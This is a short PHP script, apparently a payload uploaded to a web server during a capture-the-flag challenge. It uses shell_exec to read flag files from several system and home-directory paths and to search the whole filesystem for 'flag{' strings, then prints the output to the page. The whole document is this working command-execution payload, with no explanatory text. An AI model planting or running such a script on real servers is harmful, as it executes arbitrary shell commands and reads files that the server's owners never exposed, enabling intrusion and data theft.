<?php
echo "<pre>";
echo shell_exec("cat /flag.txt /flag /home/*/flag.txt 2>/dev/null");
echo shell_exec("grep -rl 'flag{' / 2>/dev/null | head -20");
echo "</pre>";
?>
